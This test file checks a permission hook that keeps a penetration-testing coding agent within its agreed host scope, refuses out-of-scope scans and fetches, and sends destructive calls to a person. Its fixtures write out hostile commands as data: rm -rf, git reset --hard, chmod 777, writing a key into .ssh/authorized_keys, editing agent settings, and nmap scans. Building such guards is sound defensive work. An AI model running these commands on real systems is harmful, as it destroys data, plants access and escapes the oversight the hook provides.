const ASKED: [string, Json, string][] = [
  ["Bash", { command: "rm -rf SECRET-FOLDER-16" }, "Bash (deletes files)"],
  ["Bash", { command: "git reset --hard HEAD~3" }, "Bash (rewrites or discards git history)"],
  ["Bash", { command: "pkill SECRET-PROC-16" }, "Bash (stops a process)"],
  ["Bash", { command: "chmod 777 SECRET-FOLDER-16" }, "Bash (changes permissions or owners)"],
  ["Write", { file_path: "/srv/tester/.ssh/authorized_keys", content: "SECRET-KEY-16" }, "Write (writes a system, settings or credential file)"],
  ["Edit", { file_path: "/srv/tester/.claude/settings.json", old_string: "a", new_string: "SECRET-EDIT-16" }, "Edit (edits a system, settings or credential file)"],
];

test("THE RULES FILE loads, says in its own words what it covers and what it does not, and as it is (scope not filled in) lets through no real host", () => {
  assert.deepEqual(example.tools.map((t) => [t.tool, t.label, t.decision]), [
    ["Bash", LABEL, "refuse"], ["WebFetch", FETCH_LABEL, "refuse"], ["Bash", "rewrites or discards git history", undefined], ["Bash", "deletes files", undefined], ["Bash", "stops a process", undefined], ["Bash", "changes permissions or owners", undefined],
    ["Write", "writes a system, settings or credential file", undefined], ["Edit", "edits a system, settings or credential file", undefined], ["MultiEdit", "edits a system, settings or credential file", undefined],
    ["Monitor", "starts a command this rules file does not read", "refuse"], ["PowerShell", "starts a command this rules file does not read", "refuse"], ["Tmux", "starts a command this rules file does not read", "refuse"],
  ]);
  assert.equal(LABEL, OUTSIDE_SCOPE_LABEL);
  assert.equal(example.policy.destructive, "review");
  // The placeholder scope: documentation names and addresses only. It stands twice, and the two lists are the same.
  assert.deepEqual(example.tools[0].when!.outsideScope, ["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  assert.deepEqual(example.tools[1].when, { field: "url", url: true, outsideScope: example.tools[0].when!.outsideScope });
  assert.deepEqual(example.tools.filter((t) => t.when?.outsideScope).map((t) => t.tool), ["Bash", "WebFetch"]);
  // The destructive kinds are the rules of the example for a coding agent, word for word, with no outcome of their own.
  const source = JSON.parse(readFileSync(new URL("../examples/replay/claude-code-config.json", import.meta.url), "utf8")).tools as ToolRule[];
  for (const t of example.tools.slice(2, 8)) assert.equal(t.when!.matches, source.find((s) => s.tool === t.tool && s.label === t.label)!.when!.matches, t.label);
  assert.equal(example.tools[8].when!.matches, example.tools[7].when!.matches);
  // What it says of itself.
  for (const said of [/FILL IN THE SCOPE FIRST/, /placeholders that name no real machine/, /not localhost and not 127\.0\.0\.1/, /It reads the text of a command, not what runs/, /A name that leads somewhere else/, /A program on this machine that is not what its name says/, /A tool this file does not name/, /Anything a program does after it starts/, /not a replacement for either/, /Its rules fingerprint changes when you fill in the scope/,
    /IN BOTH PLACES/, /A list left as it is puts no real host in scope, so a rule you forget refuses/, /WebSearch is NOT checked, and this file cannot check it: a search is given words, not a host/, /MCP tools are NOT checked unless you name them/, /mcp__<server>__<tool>/, /The words of a program that only prints, compares or records text are not targets either/])
    assert.match(example._about, said);
  // The two rules the file's own words show how to add are rules the hook loads.
  const shown = [...example._about.matchAll(/\{"tool": "(?:WebSearch|mcp__browser__navigate)".*?\}(?=\. )/g)].map((m) => m[0].replace("[the same list]", JSON.stringify(example.tools[0].when!.outsideScope)));
  assert.equal(shown.length, 2);
  assert.deepEqual(shown.map((text) => (JSON.parse(text) as ToolRule).tool), ["WebSearch", "mcp__browser__navigate"]);
  ruleFinder([...example.tools, ...shown.map((text) => JSON.parse(text) as ToolRule)]);
  // As it is, with nothing added, it is a hook config by itself: it names no state folder, so nothing is logged.
  const f = folder(example);
  const asIs = fileURLToPath(new URL("../examples/pentest-scope/hook-config.json", import.meta.url));
  assert.equal(f.hook("Bash", { command: "ls" }, asIs), null);
  assert.equal(f.hook("Bash", { command: "nmap app.client.test" }, asIs), null, "the placeholder is in the placeholder's scope");
  for (const command of ["nmap 127.0.0.1", "curl http://localhost:8080/", "nmap 10.0.0.5", "curl https://client.test/", "nmap 192.168.1.1"]) assert.equal(f.hook("Bash", { command }, asIs)!.permissionDecision, "deny", command);
  assert.equal(f.hook("WebFetch", { url: "https://app.client.test/", prompt: "x" }, asIs), null);
  for (const url of ["http://127.0.0.1:8080/", "https://client.test/", "http://192.168.1.1/"]) assert.equal(f.hook("WebFetch", { url, prompt: "x" }, asIs)!.permissionDecision, "deny", url);
  // A tester who fills in one list and forgets the other: the forgotten rule refuses the real host, it does not let it through.
  const half = folder({ policy: example.policy, tools: example.tools.map((t, i) => (i === 0 ? { ...t, when: { ...t.when!, outsideScope: ["10.20.0.0/16"] } } : t)) });
  assert.equal(half.hook("Bash", { command: "curl http://10.20.0.9/" }), null);
  assert.equal(half.hook("WebFetch", { url: "http://10.20.0.9/", prompt: "x" })!.permissionDecision, "deny");
});

test("THE RULES FILE with a scope filled in, through the real hook command: a host in scope passes with no opinion, in a command and in a fetch; a host outside, an address outside, a range, a variable, a targets file and a fetch of an outside host are refused, each with its reason; a search and an MCP tool no rule names pass unchecked; deletes, history rewrites, kills, permission changes and a settings or credential file go to a person; the decision log counts the reasons", () => {
  const f = folder(filled(["app.client.test", "*.staging.client.test", "198.51.100.0/24"]));
  for (const [tool, input] of PASSES) assert.equal(f.hook(tool, input), null, `${tool} ${JSON.stringify(input)}: no opinion, so Claude Code's own permission rules decide`);
  assert.equal(f.lines("decisions.jsonl").length, 0, "a call that is let through has no decision line");
  for (const [tool, input, because] of REFUSED) {
    const out = f.hook(tool, input)!;
    assert.equal(out.permissionDecision, "deny", JSON.stringify(input));
    const label = tool === "WebFetch" ? FETCH_LABEL : LABEL, what = tool === "WebFetch" ? input.url : input.command;
    assert.equal(out.permissionDecisionReason, `Gatecheck (${tool} (${label})): Refused: This call ${label} (${what === undefined ? "its target" : JSON.stringify(what)}), because ${because}; your policy refuses it.`);
  }
  for (const [tool, input, kind] of ASKED) {
    const out = f.hook(tool, input)!;
    assert.equal(out.permissionDecision, "ask", JSON.stringify(input));
    assert.ok(out.permissionDecisionReason.startsWith(`Gatecheck (${kind}): To a person: This call `) && out.permissionDecisionReason.endsWith("; your policy asks a person to confirm."), out.permissionDecisionReason);
  }
  for (const tool of ["Monitor", "PowerShell", "Tmux"]) assert.equal(f.hook(tool, { command: "nmap app.client.test" })!.permissionDecision, "deny", `${tool} is refused whole`);
  // The two logs: every call has a line; every refusal and every question has a decision, with its reason.
  const logged = f.lines("calls.jsonl"), decided = f.lines("decisions.jsonl");
  assert.equal(logged.length, PASSES.length + REFUSED.length + ASKED.length + 3);
  assert.deepEqual(decided.map((d) => [d.decision, d.action.because]), [...REFUSED.map((c) => ["refuse", c[2]]), ...ASKED.map(() => ["review", undefined]), ...[1, 2, 3].map(() => ["refuse", undefined])]);
  // The reasons can be counted, because each is one sentence of a fixed set.
  const counts: Record<string, number> = {};
  for (const d of decided) if (d.action.because) counts[d.action.because] = (counts[d.action.because] ?? 0) + 1;
  assert.deepEqual(counts, { [R.host]: 5, [R.address]: 2, [R.url]: 2, [R.range]: 1, [R.variable]: 1, [R.fromFile]: 1 });
  for (const l of [...logged, ...decided]) assert.ok(typeof l.sig === "string" && l.coding_agent === "claude-code" && /^[0-9a-f]{64}$/.test(l.rules), "each line is signed, names its agent and names its rules");
  assert.equal(new Set([...logged, ...decided].map((l) => l.rules)).size, 1);
  // A script file the command starts is read from the disk by the hook.
  writeFileSync(join(f.dir, "scan.sh"), "#!/bin/sh\nnmap -sV 192.0.2.10\n");
  writeFileSync(join(f.dir, "ok.sh"), "#!/bin/sh\nnmap -sV app.client.test\n");
  assert.equal(f.hook("Bash", { command: "bash scan.sh" })!.permissionDecisionReason.includes(`because ${R.address}`), true);
  assert.equal(f.hook("Bash", { command: "bash ok.sh" }), null);
});
